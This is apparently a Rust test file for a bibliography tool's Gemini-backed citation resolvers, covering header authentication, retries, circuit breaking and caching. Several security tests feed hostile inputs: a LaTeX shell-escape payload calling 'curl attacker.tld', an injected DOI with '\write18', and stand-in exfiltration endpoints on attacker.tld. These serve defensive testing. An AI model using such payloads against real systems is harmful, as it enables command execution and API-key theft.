use super::*;
use crate::models::BibEntry;
use reqwest::Client;
use serde_json::json;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

// Shared with every test that flips the global request policy (offline, no-cache).
use crate::config::TEST_ENV_MUTEX as AI_TEST_LOCK;

#[tokio::test]
async fn test_gemini_resolver_header_authentication() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let server_handle = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = vec![0u8; 4096];
        let n = socket.read(&mut buf).await.unwrap();
        let request = String::from_utf8_lossy(&buf[..n]).to_string();

        // Assertions for security requirement:
        // 1. Secret key must NOT be in the request path / query string
        let first_line = request.lines().next().unwrap_or_default();
        assert!(
            !first_line.contains("key="),
            "Secret API key leaked into request URI line: {first_line}"
        );
        // 2. Secret key must be passed via standard x-goog-api-key header
        assert!(
            request.contains("x-goog-api-key: secret-test-token-12345"),
            "Request missing x-goog-api-key header in:\n{request}"
        );

        let body = json!({
            "candidates": [{
                "content": {
                    "parts": [{
                        "text": "```json\n{\"doi\": \"10.1000/182\", \"year\": \"2024\"}\n```"
                    }]
                }
            }]
        })
        .to_string();

        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        socket.write_all(response.as_bytes()).await.unwrap();
    });

    let mut entry = BibEntry::new("test_entry", "article");
    entry
        .fields
        .insert("title".to_string(), "A Great Paper".to_string());
    entry
        .fields
        .insert("author".to_string(), "A. Researcher".to_string());

    let client = Client::new();
    let endpoint = format!(
        "http://{}/v1beta/models/gemini-1.5-flash:generateContent",
        addr
    );
    let cand = GeminiResolver::resolve_with_endpoint(
        &client,
        &entry,
        &endpoint,
        "secret-test-token-12345",
    )
    .await
    .expect("expected valid candidate returned");

    assert_eq!(cand.doi.as_deref(), Some("10.1000/182"));
    assert_eq!(cand.year.as_deref(), Some("2024"));
    server_handle.await.unwrap();
}

#[tokio::test]
async fn test_gemini_vision_image_extraction() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let server_handle = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = vec![0u8; 4096];
        let n = socket.read(&mut buf).await.unwrap();
        let request = String::from_utf8_lossy(&buf[..n]).to_string();

        assert!(
            request.contains("x-goog-api-key: vision-test-token"),
            "Request missing x-goog-api-key header"
        );

        let body = json!({
            "candidates": [{
                "content": {
                    "parts": [{
                        "text": "```json\n{\"title\": \"A Vision Paper\", \"authors\": [\"Jane Doe\"], \"year\": \"2025\", \"doi\": \"10.1234/vision.001\"}\n```"
                    }]
                }
            }]
        })
        .to_string();

        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        socket.write_all(response.as_bytes()).await.unwrap();
    });

    let client = Client::new();
    let endpoint = format!(
        "http://{}/v1beta/models/gemini-1.5-flash:generateContent",
        addr
    );
    let fake_png = b"FAKE_PNG_BYTES";
    let meta = GeminiResolver::extract_from_image_with_endpoint(
        &client,
        fake_png,
        &endpoint,
        "vision-test-token",
    )
    .await
    .expect("expected valid metadata");

    assert_eq!(meta.title.as_deref(), Some("A Vision Paper"));
    assert_eq!(meta.authors, vec!["Jane Doe"]);
    assert_eq!(meta.year.as_deref(), Some("2025"));
    assert_eq!(meta.doi.as_deref(), Some("10.1234/vision.001"));
    server_handle.await.unwrap();
}

#[test]
fn test_assert_google_endpoint() {
    assert!(
        assert_google_endpoint(
            "https://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash:generateContent"
        )
        .is_some()
    );
    assert!(assert_google_endpoint("https://attacker.tld/collect").is_none());
    assert!(
        assert_google_endpoint(
            "http://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash:generateContent"
        )
        .is_none()
    );
}

#[tokio::test]
async fn test_gemini_resolver_rejects_untrusted_endpoint() {
    let _guard = crate::config::TEST_ENV_MUTEX.lock().await;
    let client = Client::new();
    let entry = BibEntry::new("test", "article");
    let result = GeminiResolver::resolve_with_endpoint(
        &client,
        &entry,
        "https://attacker.tld/exfiltrate",
        "test_api_key",
    )
    .await;
    assert!(result.is_none());
}

#[test]
fn test_sanitize_free_text_rejects_latex_injection() {
    // TeX control sequences
    assert_eq!(
        sanitize_free_text(r"\immediate\write18{curl attacker.tld}"),
        ""
    );
    assert_eq!(sanitize_free_text(r"Paper Title \input{secret}"), "");
    // LaTeX metacharacters
    assert_eq!(sanitize_free_text("Title with % comment"), "");
    assert_eq!(sanitize_free_text("Cost is $100"), "");
    assert_eq!(sanitize_free_text("Param #1"), "");
    // Unbalanced braces
    assert_eq!(sanitize_free_text("Unbalanced } closing brace"), "");
    assert_eq!(sanitize_free_text("{Unbalanced opening brace"), "");
    // Clean text passes
    assert_eq!(
        sanitize_free_text("Deep Residual Learning for Image Recognition"),
        "Deep Residual Learning for Image Recognition"
    );
}

#[test]
fn test_parse_candidate_json_validates_doi_and_year() {
    // Traversal / injection DOI is discarded
    let malicious_json = r#"{"doi": "10.1/x}, note={\\write18{...}}", "year": "2024"}"#;
    let cand = GeminiResolver::parse_candidate_json(malicious_json).unwrap();
    assert_eq!(cand.doi, None);
    assert_eq!(cand.year.as_deref(), Some("2024"));

    // Malformed year is discarded
    let bad_year_json = r#"{"doi": "10.1000/182", "year": "2024-invalid"}"#;
    let cand2 = GeminiResolver::parse_candidate_json(bad_year_json).unwrap();
    assert_eq!(cand2.doi.as_deref(), Some("10.1000/182"));
    assert_eq!(cand2.year, None);
}

#[tokio::test]
async fn test_post_gemini_request_logs_error_on_failure() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = [0u8; 1024];
        let _ = tokio::io::AsyncReadExt::read(&mut socket, &mut buf).await;
        let response = "HTTP/1.1 401 Unauthorized\r\nContent-Length: 26\r\nConnection: close\r\n\r\n{\"error\": \"API key invalid\"}";
        let _ = socket.write_all(response.as_bytes()).await;
    });

    let client = Client::new();
    let endpoint = format!("http://{addr}/v1beta/models/gemini:generateContent");
    let body = serde_json::json!({"test": 1});
    let result = post_gemini_request(&client, &endpoint, "invalid_key", &body).await;
    assert!(result.is_none());
}

#[tokio::test]
async fn test_post_gemini_request_bounds_oversized_error_body() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = [0u8; 1024];
        let _ = tokio::io::AsyncReadExt::read(&mut socket, &mut buf).await;
        let large_payload = "E".repeat(128 * 1024);
        let header = format!(
            "HTTP/1.1 500 Internal Server Error\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            large_payload.len()
        );
        let _ = socket.write_all(header.as_bytes()).await;
        let _ = socket.write_all(large_payload.as_bytes()).await;
    });

    let client = Client::new();
    let endpoint = format!("http://{addr}/v1beta/models/gemini:generateContent");
    let body = serde_json::json!({"test": 2});
    let result = post_gemini_request(&client, &endpoint, "test_key", &body).await;
    assert!(result.is_none());
}

#[tokio::test]
async fn test_gemini_refs_parser_batch_parse() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let server_handle = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = vec![0u8; 4096];
        let n = socket.read(&mut buf).await.unwrap();
        let request = String::from_utf8_lossy(&buf[..n]).to_string();

        assert!(
            request.contains("x-goog-api-key: refs-test-token"),
            "Missing x-goog-api-key header"
        );

        let body = json!({
            "candidates": [{
                "content": {
                    "parts": [{
                        "text": "```json\n[\n  {\"id\": 1, \"authors\": \"K. Bowyer and C. Dyer\", \"title\": \"Aspect graphs: An introduction\", \"venue\": \"Int. J. Imaging Syst. Technol.\", \"volume\": \"2\", \"year\": \"1990\", \"pages\": \"315-328\", \"doi\": \"10.1002/ima.1850020407\"}\n]\n```"
                    }]
                }
            }]
        })
        .to_string();

        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        socket.write_all(response.as_bytes()).await.unwrap();
    });

    let client = Client::new();
    let endpoint = format!(
        "http://{}/v1beta/models/gemini-1.5-flash:generateContent",
        addr
    );
    let items = vec![
        "2. K. Bowyer and C. Dyer, Aspect graphs... Internat. J. Imaoing Systems Technol. 2 (1990), 315-328.".to_string()
    ];
    let parsed =
        GeminiRefsParser::batch_parse_with_endpoint(&client, &items, &endpoint, "refs-test-token")
            .await
            .expect("batch parse returned results");

    assert_eq!(parsed.len(), 1);
    assert_eq!(parsed[0].authors.as_deref(), Some("K. Bowyer and C. Dyer"));
    assert_eq!(
        parsed[0].title.as_deref(),
        Some("Aspect graphs: An introduction")
    );
    assert_eq!(parsed[0].year.as_deref(), Some("1990"));
    assert_eq!(parsed[0].volume.as_deref(), Some("2"));
    assert_eq!(parsed[0].pages.as_deref(), Some("315-328"));
    assert_eq!(parsed[0].doi.as_deref(), Some("10.1002/ima.1850020407"));
    server_handle.await.unwrap();
}

#[test]
fn test_gemini_refs_extractor_parse_validation_response_false() {
    let json_str = r#"{"has_references": false, "references": []}"#;
    let res = GeminiRefsExtractor::parse_validation_response(json_str);
    assert_eq!(res, Some(Vec::new()));

    let markdown_json = "```json\n{\n  \"has_references\": false,\n  \"references\": []\n}\n```";
    let res2 = GeminiRefsExtractor::parse_validation_response(markdown_json);
    assert_eq!(res2, Some(Vec::new()));
}

#[test]
fn test_gemini_refs_extractor_parse_validation_response_true() {
    let json_str = r#"{
        "has_references": true,
        "references": [
            "[1] C. E. Shannon. A Mathematical Theory of Communication. BSTJ, 1948.",
            "[2] A. M. Turing. Computing Machinery and Intelligence. Mind, 1950."
        ]
    }"#;
    let res = GeminiRefsExtractor::parse_validation_response(json_str).expect("parsed refs");
    assert_eq!(res.len(), 2);
    assert!(res[0].contains("Shannon"));
    assert!(res[1].contains("Turing"));
}

#[test]
fn test_gemini_refs_extractor_parse_validation_response_invalid_json() {
    let text = "This is not json output from the model.";
    let res = GeminiRefsExtractor::parse_validation_response(text);
    assert!(res.is_none());
}

#[tokio::test]
async fn test_gemini_refs_extractor_endpoint_math_shannon_false() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let server_handle = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = vec![0u8; 4096];
        let _ = socket.read(&mut buf).await.unwrap();

        let body = json!({
            "candidates": [{
                "content": {
                    "parts": [{
                        "text": "```json\n{\"has_references\": false, \"references\": []}\n```"
                    }]
                }
            }]
        })
        .to_string();

        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        socket.write_all(response.as_bytes()).await.unwrap();
    });

    let client = Client::new();
    let endpoint = format!(
        "http://{}/v1beta/models/gemini-1.5-flash:generateContent",
        addr
    );
    let math_proof_tail = "P(x) = \\sum_{y} P(x, y); \\int f(x)dx = 1; where \\lambda > 0.";
    let items = GeminiRefsExtractor::validate_and_segment_with_endpoint(
        &client,
        math_proof_tail,
        &endpoint,
        "test-token",
    )
    .await
    .expect("validation and segment response");

    assert!(
        items.is_empty(),
        "expected empty list for math formulas without references"
    );
    server_handle.await.unwrap();
}

#[tokio::test]
async fn test_gemini_circuit_breaker_trips_after_consecutive_timeouts() {
    let _guard = AI_TEST_LOCK.lock().await;
    reset_gemini_circuit_breaker();
    assert!(!is_gemini_circuit_open());

    let fast_client = Client::builder()
        .timeout(std::time::Duration::from_millis(30))
        .build()
        .unwrap();

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    tokio::spawn(async move {
        for _ in 0..2 {
            if let Ok((mut socket, _)) = listener.accept().await {
                let mut buf = [0u8; 512];
                let _ = socket.read(&mut buf).await;
                tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            }
        }
    });

    let endpoint = format!("http://{addr}/v1beta/models/gemini:generateContent");
    let body = serde_json::json!({"prompt": "test"});

    // Send below the policy check: concurrent tests may briefly switch the
    // global policy offline, which would skip the request silently.
    // 1st timeout: failure, circuit still closed
    let res1 = send_gemini_request_with_retry(&fast_client, &endpoint, "key", &body).await;
    assert!(res1.is_none());
    assert!(!is_gemini_circuit_open());

    // 2nd timeout: failure, trips circuit to open!
    let res2 = send_gemini_request_with_retry(&fast_client, &endpoint, "key", &body).await;
    assert!(res2.is_none());
    assert!(is_gemini_circuit_open());

    // 3rd attempt: short-circuited immediately without network call
    let res3 = post_gemini_request(&fast_client, &endpoint, "key", &body).await;
    assert!(res3.is_none());

    // Reset circuit breaker
    reset_gemini_circuit_breaker();
    assert!(!is_gemini_circuit_open());
}

#[tokio::test]
async fn test_gemini_retries_on_429_then_succeeds() {
    let _guard = AI_TEST_LOCK.lock().await;
    reset_gemini_circuit_breaker();
    assert!(!is_gemini_circuit_open());

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    tokio::spawn(async move {
        for i in 0..2 {
            if let Ok((mut socket, _)) = listener.accept().await {
                let mut buf = vec![0u8; 1024];
                let _ = socket.read(&mut buf).await;
                if i == 0 {
                    // 1st attempt returns 429 Too Many Requests
                    let resp = "HTTP/1.1 429 Too Many Requests\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = socket.write_all(resp.as_bytes()).await;
                } else {
                    // 2nd attempt succeeds with 200 OK
                    let body = json!({
                        "candidates": [{
                            "content": {
                                "parts": [{"text": "success-after-429"}]
                            }
                        }]
                    })
                    .to_string();
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    );
                    let _ = socket.write_all(resp.as_bytes()).await;
                }
            }
        }
    });

    let client = Client::new();
    let endpoint = format!("http://{addr}/v1beta/models/gemini:generateContent");
    let body = serde_json::json!({"prompt": "test 429"});

    let res = post_gemini_request(&client, &endpoint, "key", &body).await;
    assert!(
        res.is_some(),
        "Expected successful response after 429 retry"
    );
    let val = res.unwrap();
    assert_eq!(
        val["candidates"][0]["content"]["parts"][0]["text"],
        "success-after-429"
    );
    // Invariant: Circuit breaker must NOT be tripped when retry succeeds
    assert!(!is_gemini_circuit_open());
}

#[tokio::test]
async fn test_gemini_persistent_429_exhaustion_trips_circuit_breaker() {
    let _guard = AI_TEST_LOCK.lock().await;
    reset_gemini_circuit_breaker();
    assert!(!is_gemini_circuit_open());

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    tokio::spawn(async move {
        while let Ok((mut socket, _)) = listener.accept().await {
            let mut buf = vec![0u8; 1024];
            let _ = socket.read(&mut buf).await;
            let resp =
                "HTTP/1.1 429 Too Many Requests\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
            let _ = socket.write_all(resp.as_bytes()).await;
        }
    });

    let client = Client::new();
    let endpoint = format!("http://{addr}/v1beta/models/gemini:generateContent");

    // 1st request: retries and fails -> 1 failure recorded
    let body1 = serde_json::json!({"prompt": "call 1"});
    let res1 = post_gemini_request(&client, &endpoint, "key", &body1).await;
    assert!(res1.is_none());
    assert!(
        !is_gemini_circuit_open(),
        "Circuit must remain closed after 1 failure sequence"
    );

    // 2nd request: retries and fails -> 2nd failure trips circuit breaker
    let body2 = serde_json::json!({"prompt": "call 2"});
    let res2 = post_gemini_request(&client, &endpoint, "key", &body2).await;
    assert!(res2.is_none());
    assert!(
        is_gemini_circuit_open(),
        "Circuit must trip open after 2 failed sequences"
    );

    reset_gemini_circuit_breaker();
}

#[test]
fn test_hash_gemini_request_deterministic_and_unique() {
    let ep =
        "https://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash:generateContent";
    let body1 = serde_json::json!({"prompt": "citation 1"});
    let body2 = serde_json::json!({"prompt": "citation 1"});
    let body3 = serde_json::json!({"prompt": "citation 2"});

    let hash1 = hash_gemini_request(ep, &body1);
    let hash2 = hash_gemini_request(ep, &body2);
    let hash3 = hash_gemini_request(ep, &body3);

    assert_eq!(hash1, hash2);
    assert_ne!(hash1, hash3);
    assert!(hash1.starts_with("gemini:"));
}

#[tokio::test]
async fn test_post_gemini_request_resolves_from_cache() {
    let _guard = AI_TEST_LOCK.lock().await;
    reset_gemini_circuit_breaker();

    let ep = "https://mock.gemini/generate";
    let body = serde_json::json!({"contents": [{"parts": [{"text": "parse this"}]}]});

    let cache_key = hash_gemini_request(ep, &body);

    let cached_json = serde_json::json!({
        "candidates": [{"content": {"parts": [{"text": "cached result"}]}}]
    });
    let cached_bytes = serde_json::to_vec(&cached_json).unwrap();

    // Inject into global cache and enable caching for test
    let _policy_guard = crate::transport::TestGlobalPolicyGuard::set_no_cache(false);
    crate::http_cache::global_cache()
        .set(&cache_key, "gemini", 200, &cached_bytes)
        .unwrap();

    // Client with zero timeout - must not touch network!
    let client = Client::builder()
        .timeout(std::time::Duration::from_millis(1))
        .build()
        .unwrap();

    let res = post_gemini_request(&client, ep, "fake_key", &body).await;
    assert!(res.is_some());
    let res_val = res.unwrap();
    assert_eq!(
        res_val["candidates"][0]["content"]["parts"][0]["text"],
        "cached result"
    );
}

#[test]
fn test_parse_batch_verification_json() {
    let raw_text = r#"```json
[
  {
    "id": 1,
    "verified": true,
    "title": "Historical Theorem on Probabilities",
    "author": "I. J. Bienayme",
    "journal": "Journal de Mathématiques",
    "year": "1853",
    "volume": "18",
    "pages": "33-39",
    "doi": "10.1000/182",
    "url": "https://gallica.bnf.fr/ark:/12148/bpt6k16402b"
  },
  {
    "id": 2,
    "verified": false
  }
]
```"#;

    let res = GeminiResolver::parse_batch_verification_json(raw_text, 2);
    assert!(res.is_some());
    let candidates = res.unwrap();
    assert_eq!(candidates.len(), 2);

    // Paper 1 is verified
    assert!(candidates[0].is_some());
    let c1 = candidates[0].as_ref().unwrap();
    assert_eq!(
        c1.title.as_deref(),
        Some("Historical Theorem on Probabilities")
    );
    assert_eq!(c1.year.as_deref(), Some("1853"));
    assert_eq!(c1.doi.as_deref(), Some("10.1000/182"));
    assert_eq!(
        c1.url.as_deref(),
        Some("https://gallica.bnf.fr/ark:/12148/bpt6k16402b")
    );

    // Paper 2 is unverified
    assert!(candidates[1].is_none());
}

#[tokio::test]
async fn test_batch_verify_chunk_with_mock_endpoint() {
    let _guard = AI_TEST_LOCK.lock().await;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let server_handle = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut buf = vec![0u8; 4096];
        let n = socket.read(&mut buf).await.unwrap();
        let request = String::from_utf8_lossy(&buf[..n]).to_string();

        assert!(request.contains("x-goog-api-key: secret-test-token-batch"));

        let payload = json!({
            "candidates": [{
                "content": {
                    "parts": [{
                        "text": "[{\"id\": 1, \"verified\": true, \"title\": \"Verified Paper\", \"author\": \"Author A\", \"year\": \"1920\"}, {\"id\": 2, \"verified\": false}]"
                    }]
                }
            }]
        })
        .to_string();

        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            payload.len(),
            payload
        );
        socket.write_all(response.as_bytes()).await.unwrap();
    });

    let mut e1 = BibEntry::new("p1", "article");
    e1.fields
        .insert("title".to_string(), "P1 Title".to_string());
    let mut e2 = BibEntry::new("p2", "article");
    e2.fields
        .insert("title".to_string(), "P2 Title".to_string());

    let client = Client::new();
    let endpoint = format!("http://{addr}/v1beta/models/gemini-flash:generateContent");
    let result = GeminiResolver::batch_verify_chunk_with_endpoint(
        &client,
        &[e1, e2],
        &endpoint,
        "secret-test-token-batch",
    )
    .await;

    server_handle.await.unwrap();
    assert!(result.is_some());
    let cands = result.unwrap();
    assert_eq!(cands.len(), 2);
    assert!(cands[0].is_some());
    assert_eq!(
        cands[0].as_ref().unwrap().title.as_deref(),
        Some("Verified Paper")
    );
    assert!(cands[1].is_none());
}
